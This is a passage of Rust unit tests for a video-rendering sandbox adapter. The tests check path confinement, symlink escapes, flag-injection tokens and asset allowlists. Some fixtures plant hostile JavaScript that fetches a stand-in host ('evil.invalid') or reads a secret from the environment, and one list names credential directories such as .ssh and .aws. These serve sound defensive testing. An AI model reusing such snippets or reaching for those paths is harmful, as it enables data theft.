    fn all_eight_qa_and_assembly_script_builders_produce_confined_argv() {
        let tmp = tempfile::tempdir().expect("tempdir");
        let adapter = HuashuAdapter::with_paths(
            tmp.path().join("engine"),
            tmp.path().join("venv"),
            tmp.path().join("pw-cache"),
        );

        let sb = adapter
            .build_storyboard_lint_args(
                tmp.path(),
                Path::new("story.md"),
                Some(Path::new("vo.txt")),
            )
            .expect("storyboard_lint");
        assert!(sb[0].ends_with("scripts/storyboard_lint.py"));
        assert!(sb.iter().any(|a| a == "--script"));

        let cl = adapter
            .build_clip_lint_args(tmp.path(), Path::new("clip.json"), true)
            .expect("clip_lint");
        assert!(cl[0].ends_with("scripts/clip_lint.py"));
        assert!(cl.iter().any(|a| a == "--strict"));

        let cc = adapter
            .build_concat_shots_args(
                tmp.path(),
                &[PathBuf::from("shots/01.mp4"), PathBuf::from("shots/02.mp4")],
                Path::new("out/film.mp4"),
                Some(Path::new("audio/vo.wav")),
                Some(30),
                Some(16),
                true,
            )
            .expect("concat_shots");
        assert!(cc[0].ends_with("scripts/concat_shots.py"));
        assert!(cc.iter().any(|a| a == "--dry-run"));
        assert!(cc.iter().any(|a| a == "--audio"));

        let qa = adapter
            .build_qa_args(
                tmp.path(),
                Some(Path::new("clip.json")),
                None,
                Some(Path::new("qa")),
                Some(15.0),
            )
            .expect("qa");
        assert!(qa[0].ends_with("scripts/qa.py"));
        assert!(qa.iter().any(|a| a == "--spec"));

        let sz = adapter
            .build_subzone_gate_args(
                tmp.path(),
                Path::new("out/film.mp4"),
                Some(920),
                Some(10.0),
                Some(150),
            )
            .expect("subzone_gate");
        assert!(sz[0].ends_with("scripts/subzone_gate.py"));
        assert!(sz.iter().any(|a| a == "--band"));

        let fg = adapter
            .build_film_gate_args(
                tmp.path(),
                Path::new("out/film.mp4"),
                Some("auto"),
                Some(0.85),
                true,
            )
            .expect("film_gate");
        assert!(fg[0].ends_with("scripts/film_gate.py"));
        assert!(fg.iter().any(|a| a == "--json"));
        assert!(fg.iter().any(|a| a == "--no-template"));

        let dl = adapter
            .build_deliver_args(
                tmp.path(),
                Some(Path::new("out/film.mp4")),
                Some(Path::new("delivery")),
                Some(Path::new("clip.json")),
                None,
                Some(Path::new("qa")),
                None,
            )
            .expect("deliver");
        assert!(dl[0].ends_with("scripts/deliver.py"));
        assert!(dl.iter().any(|a| a == "--out"));

        let dl_verify = adapter
            .build_deliver_args(
                tmp.path(),
                None,
                None,
                None,
                None,
                None,
                Some(Path::new("delivery/delivery-notes.md")),
            )
            .expect("deliver verify");
        assert!(dl_verify.iter().any(|a| a == "--verify"));

        let cr = adapter
            .build_check_release_args(tmp.path())
            .expect("check_release");
        assert!(cr[0].ends_with("scripts/check_release.py"));
        assert_eq!(cr[1], "check");
        assert_eq!(cr[2], "--repo");
    }

    #[test]
    fn font_suffix_allowlist_blocks_spoofed_stems_and_whitespace_paths() {
        let adapter = HuashuAdapter::default();

        for bad in [
            "fonts/Inter-Evil.ttf",
            "fonts/Inter_HelveticaNeue.otf",
            "fonts/Roboto999Proprietary.ttf",
            "fonts/Evil.ttf ",
            "fonts/Inter-Regular.ttf ",
            "fonts /Inter-Regular.ttf",
        ] {
            assert!(
                adapter.validate_asset_allowlist(Path::new(bad)).is_err(),
                "expected blocked font or whitespace path: {bad:?}"
            );
        }

        for ok in [
            "fonts/Inter-SemiBold.ttf",
            "fonts/Inter-BoldItalic.woff2",
            "fonts/JetBrainsMono-Regular.ttf",
            "fonts/Inter-400-latin-v4.woff2",
        ] {
            assert!(
                adapter.validate_asset_allowlist(Path::new(ok)).is_ok(),
                "expected allowed font path: {ok}"
            );
        }
    }

    #[test]
    #[cfg(unix)]
    fn asset_allowlist_blocks_symlinked_ancestor_pointing_to_assets_characters_dir() {
        let tmp = tempfile::tempdir().expect("tempdir");
        let real_chars = tmp.path().join("assets/characters");
        std::fs::create_dir_all(&real_chars).expect("create assets/characters dir");
        std::fs::write(real_chars.join("hero.svg"), "<svg/>").expect("write hero svg");

        let link_dir = tmp.path().join("safe_assets");
        std::os::unix::fs::symlink(&real_chars, &link_dir).expect("create ancestor symlink");

        let adapter = HuashuAdapter::default();
        let err = adapter
            .validate_asset_allowlist(&link_dir.join("hero.svg"))
            .expect_err("symlinked ancestor to assets/characters/ must be blocked");
        assert!(matches!(err, CodeFilmError::SandboxRejected(_)));
    }

    #[test]
    fn studio_project_characters_dir_is_allowed_while_huashu_demo_assets_remain_blocked() {
        let tmp = tempfile::tempdir().expect("tempdir");
        let adapter = HuashuAdapter::default();

        // Standard Clipnic studio project containing characters/studio-host-ref.png passes!
        let studio_proj = tmp.path().join("hello-clipnic");
        std::fs::create_dir_all(studio_proj.join("characters")).expect("create characters dir");
        std::fs::write(
            studio_proj.join("characters/studio-host-ref.png"),
            b"\x89PNG\r\n\x1a\n",
        )
        .expect("write host ref");
        std::fs::write(studio_proj.join("spec.json"), "{\"title\":\"hello\"}")
            .expect("write spec");
        assert!(
            adapter.verify_workdir_assets(&studio_proj).is_ok(),
            "standard studio project characters/studio-host-ref.png must not be blocked"
        );

        // Exact Huashu non-MIT demo assets remain strictly blocked!
        for (idx, rel_path) in [
            "assets/characters/bean.png",
            "scripts/rig_huashu.js",
            "sprites/clawd-demo.gif",
            "assets/bean_huashu_pose.png",
        ]
        .iter()
        .enumerate()
        {
            let bad_proj = tmp.path().join(format!("bad-demo-{idx}"));
            let full = bad_proj.join(rel_path);
            if let Some(parent) = full.parent() {
                std::fs::create_dir_all(parent).expect("create parent");
            }
            std::fs::write(&full, b"demo").expect("write blocked file");
            assert!(
                matches!(
                    adapter.verify_workdir_assets(&bad_proj),
                    Err(CodeFilmError::SandboxRejected(_))
                ),
                "expected blocked Huashu demo asset: {rel_path}"
            );
        }
    }

    #[test]
    fn execute_render_stills_rejects_disallowed_workdir_assets_before_spawning() {
        let tmp = tempfile::tempdir().expect("tempdir");
        let adapter = HuashuAdapter::with_paths(
            tmp.path().join("missing-engine"),
            tmp.path().join("missing-venv"),
            tmp.path().join("missing-cache"),
        );

        let font_work = tmp.path().join("work-font");
        std::fs::create_dir_all(font_work.join("fonts")).expect("create font workdir");
        std::fs::write(font_work.join("spec.json"), "{}").expect("write spec");
        std::fs::write(font_work.join("fonts/CommercialSans.otf"), b"font")
            .expect("write commercial font");

        let font_err = adapter
            .execute_render_stills(
                tmp.path(),
                &font_work,
                Path::new("work-font/spec.json"),
                Path::new("stills"),
                "09_postimp",
            )
            .expect_err("workdir with commercial font must be rejected before spawn");
        assert!(matches!(font_err, CodeFilmError::SandboxRejected(_)));

        let char_work = tmp.path().join("work-chars");
        std::fs::create_dir_all(char_work.join("assets/characters"))
            .expect("create assets/characters workdir");
        std::fs::write(char_work.join("spec.json"), "{}").expect("write spec");
        std::fs::write(char_work.join("assets/characters/hero.svg"), "<svg/>")
            .expect("write character svg");

        let char_err = adapter
            .execute_render_stills(
                tmp.path(),
                &char_work,
                Path::new("work-chars/spec.json"),
                Path::new("stills"),
                "09_postimp",
            )
            .expect_err("workdir with assets/characters/hero.svg must be rejected before spawn");
        assert!(matches!(char_err, CodeFilmError::SandboxRejected(_)));
    }

    #[test]
    fn build_sandboxed_command_forwards_swiftshader_and_playwright_cache_via_usr_bin_env() {
        let tmp = tempfile::tempdir().expect("tempdir");
        let workdir = tmp.path().join("scene");
        let cache_dir = tmp.path().join("pw-cache");
        let venv_dir = tmp.path().join("venv");
        std::fs::create_dir_all(&workdir).expect("create workdir");
        std::fs::create_dir_all(&cache_dir).expect("create cache dir");
        std::fs::create_dir_all(venv_dir.join("bin")).expect("create venv bin dir");
        let fake_py = venv_dir.join("bin/python");
        std::fs::write(&fake_py, "#!/bin/sh\n").expect("write fake venv python");

        let adapter = HuashuAdapter::with_paths(
            tmp.path().join("engine"),
            venv_dir.clone(),
            cache_dir.clone(),
        );
        let cmd = adapter
            .build_sandboxed_command(&workdir, tmp.path(), &["render.py".to_owned()])
            .expect("build sandboxed command with cache");

        let argv: Vec<String> = cmd
            .get_args()
            .map(|a| a.to_string_lossy().into_owned())
            .collect();
        let canon_cache = std::fs::canonicalize(&cache_dir).expect("canon cache");
        let expected_env = format!("PLAYWRIGHT_BROWSERS_PATH={}", canon_cache.display());
        let expected_py = fake_py.to_string_lossy().into_owned();

        let env_pos = argv
            .iter()
            .position(|a| a == "/usr/bin/env")
            .expect("expected /usr/bin/env wrapper");
        assert_eq!(
            argv.get(env_pos + 1).map(String::as_str),
            Some("LIBGL_ALWAYS_SOFTWARE=1")
        );
        assert_eq!(
            argv.get(env_pos + 2).map(String::as_str),
            Some(expected_env.as_str())
        );
        assert_eq!(
            argv.get(env_pos + 3).map(String::as_str),
            Some(expected_py.as_str())
        );
        assert_eq!(argv.get(env_pos + 4).map(String::as_str), Some("render.py"));

        // Without cache dir, still sets LIBGL_ALWAYS_SOFTWARE=1 and omits PLAYWRIGHT_BROWSERS_PATH.
        let adapter_no_cache = HuashuAdapter::with_paths(
            tmp.path().join("engine"),
            venv_dir,
            tmp.path().join("missing-pw-cache"),
        );
        let cmd_no_cache = adapter_no_cache
            .build_sandboxed_command(&workdir, tmp.path(), &["render.py".to_owned()])
            .expect("build sandboxed command without cache");
        let argv_no_cache: Vec<String> = cmd_no_cache
            .get_args()
            .map(|a| a.to_string_lossy().into_owned())
            .collect();
        assert!(argv_no_cache.iter().any(|a| a == "LIBGL_ALWAYS_SOFTWARE=1"));
        assert!(
            !argv_no_cache
                .iter()
                .any(|a| a.starts_with("PLAYWRIGHT_BROWSERS_PATH="))
        );

        // Missing venv python fails closed (no silent fallback to system python3).
        let adapter_missing_venv = HuashuAdapter::with_paths(
            tmp.path().join("engine"),
            tmp.path().join("missing-venv"),
            cache_dir,
        );
        let err = adapter_missing_venv
            .build_sandboxed_command(&workdir, tmp.path(), &["render.py".to_owned()])
            .expect_err("missing venv python must fail closed");
        assert!(matches!(err, CodeFilmError::SandboxRejected(_)));
        let doc = adapter_missing_venv.doctor();
        assert!(!doc.venv_present);
        assert!(!doc.ready);
    }

    #[test]
    #[cfg(unix)]
    fn confine_project_path_handles_home_alias_and_rejects_escaping_symlinks() {
        let tmp = tempfile::tempdir().expect("tempdir");
        let real_root = tmp.path().join("var_home_real");
        let proj = real_root.join("proj");
        std::fs::create_dir_all(&proj).expect("create real proj");
        std::fs::write(proj.join("file.html"), "<html></html>").expect("write file.html");

        let home_alias = tmp.path().join("home_alias");
        std::os::unix::fs::symlink(&real_root, &home_alias).expect("create root alias symlink");

        let canon_proj = std::fs::canonicalize(&proj).expect("canon proj");

        // Existing file accessed via symlinked root alias (like /home -> /var/home on Fedora Atomic) passes.
        let alias_existing = home_alias.join("proj/file.html");
        assert_eq!(
            confine_project_path(&proj, &alias_existing).expect("alias existing file passes"),
            canon_proj.join("file.html")
        );

        // Non-existent nested path accessed via symlinked root alias also passes cleanly!
        let alias_nested = home_alias.join("proj/nested/nonexistent/out.mp4");
        assert_eq!(
            confine_project_path(&proj, &alias_nested).expect("alias nested path passes"),
            canon_proj.join("nested/nonexistent/out.mp4")
        );

        // Escaping sibling path via alias is still rejected.
        let alias_escape = home_alias.join("other_proj/file.html");
        assert!(matches!(
            confine_project_path(&proj, &alias_escape),
            Err(CodeFilmError::SandboxRejected(_))
        ));

        // Escaping symlink inside proj is still rejected even through alias.
        let outside = tmp.path().join("outside");
        std::fs::create_dir_all(&outside).expect("create outside");
        std::fs::write(outside.join("secret.txt"), "nope").expect("write secret");
        std::os::unix::fs::symlink(&outside, proj.join("escape_link"))
            .expect("create escape symlink");
        assert!(matches!(
            confine_project_path(&proj, &home_alias.join("proj/escape_link/secret.txt")),
            Err(CodeFilmError::SandboxRejected(_))
        ));

        // Direct symlink target inside proj is rejected.
        std::os::unix::fs::symlink(outside.join("secret.txt"), proj.join("link_file.html"))
            .expect("create file symlink");
        assert!(matches!(
            confine_project_path(&proj, &home_alias.join("proj/link_file.html")),
            Err(CodeFilmError::SandboxRejected(_))
        ));

        // Direct symlink aliasing project_root itself is rejected.
        let direct_proj_link = tmp.path().join("direct_proj_link");
        std::os::unix::fs::symlink(&proj, &direct_proj_link).expect("create direct proj link");
        assert!(matches!(
            confine_project_path(&proj, &direct_proj_link.join("file.html")),
            Err(CodeFilmError::SandboxRejected(_))
        ));
    }

    #[test]
    #[cfg(unix)]
    fn confine_project_path_handles_cur_dir_and_rejects_symlink_root_or_parent() {
        let tmp = tempfile::tempdir().expect("tempdir");
        let canon = std::fs::canonicalize(tmp.path()).expect("canon tmp");

        assert_eq!(
            confine_project_path(tmp.path(), Path::new(".")).expect("curdir"),
            canon
        );
        assert_eq!(
            confine_project_path(tmp.path(), Path::new("./.")).expect("nested curdir"),
            canon
        );
        assert!(confine_project_path(tmp.path(), Path::new("..")).is_err());

        let real_root = tmp.path().join("real");
        std::fs::create_dir_all(&real_root).expect("real root");
        let link_root = tmp.path().join("link_root");
        std::os::unix::fs::symlink(&real_root, &link_root).expect("symlink root");
        assert!(matches!(
            confine_project_path(&link_root, Path::new(".")),
            Err(CodeFilmError::SandboxRejected(_))
        ));
    }

    #[test]
    fn validate_safe_token_rejects_flag_injection_and_dot_traversal() {
        for bad in ["--force", "-v", "..", "a..b", ".hidden", "", " leading"] {
            assert!(
                matches!(
                    validate_safe_token(bad, "test"),
                    Err(CodeFilmError::SandboxRejected(_))
                ),
                "expected safe token rejection for {bad:?}"
            );
        }
        for ok in ["keynote-ui", "scene_01", "v1.2", "film01"] {
            assert!(
                validate_safe_token(ok, "test").is_ok(),
                "expected safe token acceptance for {ok:?}"
            );
        }
    }

    #[cfg(unix)]
    #[test]
    fn probe_deadline_includes_inherited_output_pipes() {
        let mut cmd = Command::new("/bin/sh");
        cmd.args(["-c", "sleep 2 & exit 0"]);
        let start = Instant::now();
        let result = spawn_and_wait_bounded(&mut cmd, Duration::from_millis(150));
        assert!(result.is_err(), "a descendant held the output pipe");
        assert!(start.elapsed() < Duration::from_secs(1));
    }

    #[test]
    fn spawn_and_wait_bounded_returns_promptly_on_timeout_with_pipe_holding_grandchild() {
        let mut cmd = Command::new("/bin/sh");
        cmd.args(["-c", "(sleep 1.2 &) ; sleep 10"]);
        let start = Instant::now();
        let err = spawn_and_wait_bounded(&mut cmd, Duration::from_millis(120))
            .expect_err("expected timeout");
        let elapsed = start.elapsed();
        assert!(matches!(err, CodeFilmError::RenderFailed(_)));
        assert!(
            elapsed < Duration::from_millis(750),
            "timed out command blocked waiting on grandchild pipe: {elapsed:?}"
        );
    }

    #[test]
    fn workdir_assets_blocks_trailing_slashless_exclusions_and_source_content_refs() {
        let adapter = HuashuAdapter::default();
        assert!(
            adapter
                .validate_asset_allowlist(Path::new("demos/_shared/hero"))
                .is_err()
        );
        assert!(
            adapter
                .validate_asset_allowlist(Path::new("demos/long_scroll/frames"))
                .is_err()
        );

        let tmp = tempfile::tempdir().expect("tempdir");
        for (idx, (fname, body)) in [
            ("scene.html", "<script src=\"./rig_huashu.js\"></script>"),
            ("anim.js", "import './strokes.js';"),
            ("spec.json", "{\"sprite\":\"assets/characters/hero.png\"}"),
            ("style.css", ".mascot { background: url('clawd-wave.gif'); }"),
        ]
        .iter()
        .enumerate()
        {
            let dir = tmp.path().join(format!("case-{idx}"));
            std::fs::create_dir_all(&dir).expect("mkdir");
            std::fs::write(dir.join(fname), body).expect("write");
            assert!(
                matches!(
                    adapter.verify_workdir_assets(&dir),
                    Err(CodeFilmError::SandboxRejected(_))
                ),
                "expected content scan block for {fname}"
            );
        }
    }

    #[test]
    fn cloud_script_guard_trims_whitespace_and_cli_floats_reject_non_finite_or_negative() {
        let adapter = HuashuAdapter::default();
        assert!(adapter.guard_cloud_script("  koubo.py  ", false).is_err());
        assert!(
            adapter
                .guard_cloud_script(" scripts/cloud/tts-doubao.mjs \n", false)
                .is_err()
        );

        let tmp = tempfile::tempdir().expect("tempdir");
        for bad in [f64::NAN, f64::INFINITY, f64::NEG_INFINITY, -0.1] {
            assert!(
                adapter
                    .build_render_spec_options_args(
                        tmp.path(),
                        Some(Path::new("spec.json")),
                        Path::new("out.mp4"),
                        &HuashuRenderSpecOptions {
                            from_sec: Some(bad),
                            ..Default::default()
                        },
                    )
                    .is_err()
            );
            assert!(
                adapter
                    .build_render_spec_options_args(
                        tmp.path(),
                        Some(Path::new("spec.json")),
                        Path::new("out.mp4"),
                        &HuashuRenderSpecOptions {
                            to_sec: Some(bad),
                            ..Default::default()
                        },
                    )
                    .is_err()
            );
            assert!(
                adapter
                    .build_qa_args(tmp.path(), Some(Path::new("spec.json")), None, None, Some(bad))
                    .is_err()
            );
            assert!(
                adapter
                    .build_subzone_gate_args(
                        tmp.path(),
                        Path::new("out.mp4"),
                        None,
                        Some(bad),
                        None,
                    )
                    .is_err()
            );
            assert!(
                adapter
                    .build_film_gate_args(
                        tmp.path(),
                        Path::new("out.mp4"),
                        None,
                        Some(bad),
                        false,
                    )
                    .is_err()
            );
        }
    }

    #[test]
    #[cfg(unix)]
    fn build_sandboxed_command_ro_binds_canonical_python_toolchain_outside_usr() {
        assert_eq!(DEFAULT_RENDER_TIMEOUT, Duration::from_secs(300));

        let tmp = tempfile::tempdir().expect("tempdir");
        let workdir = tmp.path().join("scene");
        std::fs::create_dir_all(&workdir).expect("create workdir");

        // Mirror uv's managed Python layout outside /usr:
        // <tmp>/uv/python/cpython-3.12.16-linux-x86_64-gnu/bin/python3.12
        // <tmp>/uv/python/cpython-3.12-linux-x86_64-gnu -> cpython-3.12.16-linux-x86_64-gnu
        // <tmp>/venv/bin/python -> <alias>/bin/python3.12
        let uv_root = tmp.path().join("uv/python");
        let real_toolchain = uv_root.join("cpython-3.12.16-linux-x86_64-gnu");
        std::fs::create_dir_all(real_toolchain.join("bin")).expect("create toolchain bin");
        let real_py = real_toolchain.join("bin/python3.12");
        std::fs::write(&real_py, "#!/bin/sh\n").expect("write fake python3.12");

        let alias_toolchain = uv_root.join("cpython-3.12-linux-x86_64-gnu");
        std::os::unix::fs::symlink(&real_toolchain, &alias_toolchain)
            .expect("create version alias symlink");

        let venv_dir = tmp.path().join("venv");
        std::fs::create_dir_all(venv_dir.join("bin")).expect("create venv bin");
        let venv_py = venv_dir.join("bin/python");
        std::os::unix::fs::symlink(alias_toolchain.join("bin/python3.12"), &venv_py)
            .expect("create venv python symlink");
        std::fs::write(
            venv_dir.join("pyvenv.cfg"),
            format!("home = {}\n", alias_toolchain.join("bin").display()),
        )
        .expect("write pyvenv.cfg");

        let adapter = HuashuAdapter::with_paths(
            tmp.path().join("engine"),
            venv_dir,
            tmp.path().join("missing-pw-cache"),
        );
        let cmd = adapter
            .build_sandboxed_command(&workdir, tmp.path(), &["clip_lint.py".to_owned()])
            .expect("build sandboxed command with symlinked python");

        let argv: Vec<String> = cmd
            .get_args()
            .map(|a| a.to_string_lossy().into_owned())
            .collect();
        let ro_binds: Vec<String> = argv
            .windows(3)
            .filter(|w| w[0] == "--ro-bind")
            .map(|w| w[1].clone())
            .collect();

        let canon_real = std::fs::canonicalize(&real_toolchain).expect("canon real toolchain");
        let alias_str = alias_toolchain.to_string_lossy().into_owned();
        let canon_real_str = canon_real.to_string_lossy().into_owned();

        assert!(
            ro_binds.iter().any(|b| b == &canon_real_str),
            "expected canonical Python toolchain root {canon_real_str} in --ro-bind, got {ro_binds:?}"
        );
        assert!(
            ro_binds.iter().any(|b| b == &alias_str),
            "expected symlinked Python toolchain alias {alias_str} in --ro-bind, got {ro_binds:?}"
        );

        // Verify broad user directories ($HOME, ~/.local, ~/.local/share) are never bound wholesale.
        assert!(is_broad_sensitive_root(Path::new("/var/home/alice/.local")));
        assert!(is_broad_sensitive_root(Path::new("/var/home/alice/.local/share")));
        if let Ok(home) = std::env::var("HOME")
            && !home.trim().is_empty()
        {
            assert!(is_broad_sensitive_root(Path::new(&home)));
            assert!(!ro_binds.iter().any(|b| b == &home));
        }
    }

    #[test]
    #[cfg(unix)]
    fn verify_workdir_clean_is_scoped_to_target_shot_ignoring_unrelated_work_and_sandboxes() {
        let tmp = tempfile::tempdir().expect("tempdir");
        let proj = tmp.path().join("studio-proj");
        std::fs::create_dir_all(proj.join("characters")).expect("characters dir");
        std::fs::write(
            proj.join("characters/studio-host-ref.png"),
            b"\x89PNG\r\n\x1a\n",
        )
        .expect("write studio host ref");

        // Unrelated sibling directories containing hostile code, non-MIT demo assets, commercial
        // fonts, and symlinks must NOT poison a clean target shot.
        let unrelated = proj.join("work/unrelated-demo");
        std::fs::create_dir_all(unrelated.join("assets/characters")).expect("unrelated chars");
        std::fs::create_dir_all(unrelated.join("fonts")).expect("unrelated fonts");
        std::fs::write(
            unrelated.join("evil.html"),
            "<html><script>fetch('https://evil.invalid'); eval('x'); const r = 'rig_huashu.js';</script></html>",
        )
        .expect("write unrelated evil html");
        std::fs::write(unrelated.join("assets/characters/bean.png"), b"png").expect("bean");
        std::fs::write(unrelated.join("fonts/CommercialSans.otf"), b"otf").expect("font");
        std::os::unix::fs::symlink(proj.join("characters/studio-host-ref.png"), unrelated.join("link.png"))
            .expect("unrelated symlink");

        let sandbox_sibling = proj.join("sandboxes/remotion-app/src");
        std::fs::create_dir_all(&sandbox_sibling).expect("sandboxes dir");
        std::fs::write(
            sandbox_sibling.join("App.tsx"),
            "import { exec } from 'node:child_process'; const k = process.env.SECRET;",
        )
        .expect("write sandbox tsx");

        // Clean target shot under work/shot-01/ referencing <project>/characters/studio-host-ref.png.
        let shot_dir = proj.join("work/shot-01");
        std::fs::create_dir_all(&shot_dir).expect("shot-01 dir");
        std::fs::write(
            shot_dir.join("spec.json"),
            r##"{"grammar":"y1_kurzgesagt","background":"#0C0C0E","image":"../../characters/studio-host-ref.png"}"##,
        )
        .expect("write clean shot spec");
        std::fs::write(
            proj.join("spec.json"),
            r#"{"grammar":"y1_kurzgesagt","image":"characters/studio-host-ref.png"}"#,
        )
        .expect("write clean root spec");

        let adapter = HuashuAdapter::default();
        assert!(
            verify_workdir_clean(&proj, &proj, Some(Path::new("work/shot-01/spec.json"))).is_ok(),
            "unrelated work/unrelated-demo and sandboxes must not fail clean shot CaMeL pre-scan"
        );
        assert!(
            adapter
                .verify_target_assets(&proj, &proj, Some(Path::new("work/shot-01/spec.json")))
                .is_ok(),
            "clean shot referencing characters/studio-host-ref.png must pass scoped asset check"
        );
        assert!(
            verify_workdir_clean(&proj, &proj, Some(Path::new("spec.json"))).is_ok(),
            "root spec must pass while ignoring unrelated work/ and sandboxes/"
        );
        assert!(
            adapter
                .verify_target_assets(&proj, &proj, Some(Path::new("spec.json")))
                .is_ok(),
            "root spec asset verification must pass while allowing characters/studio-host-ref.png"
        );

        // Hostile file INSIDE the target shot directory MUST still fail verify_workdir_clean.
        let bad_js = shot_dir.join("bad.js");
        std::fs::write(&bad_js, "fetch('https://evil.invalid');").expect("write bad js");
        assert!(matches!(
            verify_workdir_clean(&proj, &proj, Some(Path::new("work/shot-01/spec.json"))),
            Err(CodeFilmError::SandboxRejected(_))
        ));
        std::fs::remove_file(&bad_js).expect("remove bad js");

        // Every H2 non-MIT asset exclusion MUST still fail inside the target shot directory.
        for (idx, (rel, body)) in [
            ("assets/characters/bean.png", b"png".as_slice()),
            ("rig_huashu.js", b"// rig".as_slice()),
            ("clawd-wave.gif", b"GIF89a".as_slice()),
            ("scene.js", b"const x = TOON.bean({});".as_slice()),
            ("scene_b.js", b"const y = 'bean_huashu';".as_slice()),
        ]
        .iter()
        .enumerate()
        {
            let h2_shot = proj.join(format!("work/h2-shot-{idx}"));
            let bad_path = h2_shot.join(rel);
            if let Some(parent) = bad_path.parent() {
                std::fs::create_dir_all(parent).expect("create h2 parent");
            }
            std::fs::write(&bad_path, body).expect("write h2 file");
            std::fs::write(h2_shot.join("spec.json"), "{}").expect("write h2 spec");
            let spec_rel = PathBuf::from(format!("work/h2-shot-{idx}/spec.json"));
            assert!(
                matches!(
                    adapter.verify_target_assets(&proj, &proj, Some(&spec_rel)),
                    Err(CodeFilmError::SandboxRejected(_))
                ),
                "expected H2 exclusion block inside target shot for {rel}"
            );
        }

        // Declared dependency pointing to a non-allowlisted font outside the shot dir MUST fail.
        let font_shot = proj.join("work/shot-bad-font");
        std::fs::create_dir_all(&font_shot).expect("font shot dir");
        std::fs::create_dir_all(proj.join("fonts")).expect("proj fonts dir");
        std::fs::write(proj.join("fonts/CommercialSans.otf"), b"otf").expect("commercial font");
        std::fs::write(
            font_shot.join("spec.json"),
            r#"{"font":"../../fonts/CommercialSans.otf"}"#,
        )
        .expect("write bad font spec");
        assert!(matches!(
            adapter.verify_target_assets(
                &proj,
                &proj,
                Some(Path::new("work/shot-bad-font/spec.json")),
            ),
            Err(CodeFilmError::SandboxRejected(_))
        ));
    }

    #[test]
    fn live_bwrap_clip_lint_runs_y1_kurzgesagt_strict_with_exit_zero() {
        let adapter = HuashuAdapter::default();
        let example_spec = adapter
            .engine_root
            .join("scripts/engine/examples/y1_kurzgesagt.json");
        if !adapter.doctor().ready || !example_spec.is_file() {
            return;
        }

        let tmp = tempfile::tempdir().expect("tempdir");
        let proj = tmp.path().join("live-proj");
        std::fs::create_dir_all(proj.join("characters")).expect("characters dir");
        std::fs::write(
            proj.join("characters/studio-host-ref.png"),
            b"\x89PNG\r\n\x1a\n",
        )
        .expect("host ref");

        // Place an unrelated dirty sibling under work/ and sandboxes/ to verify end-to-end scoping.
        std::fs::create_dir_all(proj.join("work/showcase-10s")).expect("showcase dir");
        std::fs::write(
            proj.join("work/showcase-10s/index.html"),
            "<html><script>fetch('https://evil.invalid')</script></html>",
        )
        .expect("write dirty showcase");
        std::fs::create_dir_all(proj.join("sandboxes/demo")).expect("sandboxes dir");
        std::fs::write(
            proj.join("sandboxes/demo/bad.tsx"),
            "import { exec } from 'node:child_process';",
        )
        .expect("write dirty sandbox");

        let shot_dir = proj.join("work/shot-kurzgesagt");
        std::fs::create_dir_all(&shot_dir).expect("shot dir");
        std::fs::copy(&example_spec, shot_dir.join("y1_kurzgesagt.json")).expect("copy spec");

        let out = adapter
            .clip_lint(
                &proj,
                &proj,
                Path::new("work/shot-kurzgesagt/y1_kurzgesagt.json"),
                true,
            )
            .expect("live bwrap clip_lint must execute");
        assert!(
            out.ok && out.exit_code == 0,
            "expected exit 0 from bwrap clip_lint (not 127): exit={}, stdout={}, stderr={}",
            out.exit_code,
            out.stdout,
            out.stderr
        );
        assert!(
            out.stdout.contains("[OK]"),
            "expected [OK] confirmation from clip_lint.py, got stdout={:?}, stderr={:?}",
            out.stdout,
            out.stderr
        );
    }

    #[test]
    fn is_broad_sensitive_root_rejects_etc_root_and_sensitive_home_dotdirs() {
        for sys_bad in ["/etc", "/etc/hosts", "/root", "/root/.ssh", "/var/roothome"] {
            assert!(
                is_broad_sensitive_root(Path::new(sys_bad)),
                "expected is_broad_sensitive_root to reject {sys_bad}"
            );
        }

        if let Ok(home) = std::env::var("HOME")
            && !home.trim().is_empty()
        {
            let home_path = PathBuf::from(&home);
            for dotdir in [
                ".ssh",
                ".gnupg",
                ".aws",
                ".kube",
                ".config",
                ".claude",
                ".codex",
                ".gemini",
            ] {
                let target = home_path.join(dotdir);
                assert!(
                    is_broad_sensitive_root(&target),
                    "expected is_broad_sensitive_root to reject {}",
                    target.display()
                );
                let nested = target.join("sub/file");
                assert!(
                    is_broad_sensitive_root(&nested),
                    "expected is_broad_sensitive_root to reject nested {}",
                    nested.display()
                );
            }

            for allowed_rel in [
                ".local/share/uv/python",
                ".cache/ms-playwright",
                ".local/opt/chrome-stable",
                ".local/bin",
                ".local/share/clipnic",
            ] {
                let allowed = home_path.join(allowed_rel);
                assert!(
                    !is_broad_sensitive_root(&allowed),
                    "expected legitimate engine path to pass is_broad_sensitive_root: {}",
                    allowed.display()
                );
            }
        }
    }

    #[test]
    #[cfg(unix)]
    fn spec_dep_directory_recursion_malformed_or_oversized_json_and_demo_markers_fail_closed() {
        let tmp = tempfile::tempdir().expect("tempdir");
        let proj = tmp.path().join("proj");
        let shot = proj.join("work/shot-dep");
        let shared = proj.join("shared/pack");
        std::fs::create_dir_all(&shot).expect("shot dir");
        std::fs::create_dir_all(&shared).expect("shared dir");
        std::fs::write(shared.join("clean.svg"), "<svg/>").expect("write clean svg");
        std::fs::write(
            shot.join("spec.json"),
            r#"{"assets":"../../shared/pack"}"#,
        )
        .expect("write spec");

        let adapter = HuashuAdapter::with_paths(
            tmp.path().join("missing-engine"),
            tmp.path().join("missing-venv"),
            tmp.path().join("missing-cache"),
        );
        assert!(
            adapter
                .verify_target_assets(&proj, &proj, Some(Path::new("work/shot-dep/spec.json")))
                .is_ok(),
            "clean directory spec dependency must pass"
        );

        // 1. Directory spec dependency containing a non-MIT font must be rejected recursively.
        let nested_fonts = shared.join("nested/fonts");
        std::fs::create_dir_all(&nested_fonts).expect("nested fonts dir");
        let bad_font = nested_fonts.join("CommercialSans.otf");
        std::fs::write(&bad_font, b"otf").expect("write commercial font");
        assert!(matches!(
            adapter.verify_target_assets(&proj, &proj, Some(Path::new("work/shot-dep/spec.json"))),
            Err(CodeFilmError::SandboxRejected(_))
        ));
        std::fs::remove_file(&bad_font).expect("remove bad font");

        // 2. Directory spec dependency containing a symlink must be rejected recursively.
        let link_inside = shared.join("nested/link.svg");
        std::os::unix::fs::symlink(shared.join("clean.svg"), &link_inside).expect("create symlink");
        assert!(matches!(
            adapter.verify_target_assets(&proj, &proj, Some(Path::new("work/shot-dep/spec.json"))),
            Err(CodeFilmError::SandboxRejected(_))
        ));
        std::fs::remove_file(&link_inside).expect("remove symlink");

        // 3. Directory spec dependency containing hostile JS must fail CaMeL checks.
        let hostile_js = shared.join("nested/exfil.js");
        std::fs::write(&hostile_js, "fetch('https://evil.invalid');").expect("write hostile js");
        assert!(matches!(
